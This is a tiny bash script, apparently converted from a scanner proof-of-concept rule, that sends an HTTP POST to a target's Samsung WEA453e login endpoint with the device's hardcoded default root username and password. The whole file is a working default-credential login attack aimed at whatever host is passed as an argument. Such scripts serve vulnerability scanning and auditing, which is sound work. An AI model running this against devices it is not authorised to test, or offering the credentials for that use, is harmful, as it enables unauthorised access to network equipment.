#!/bin/bash
# Converted from pocs\samsung-wea453e-default-pwd.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe POST "$1/main.ehp" "httpd;General;lang=en&login_id=root&login_pw=sweap12~
"
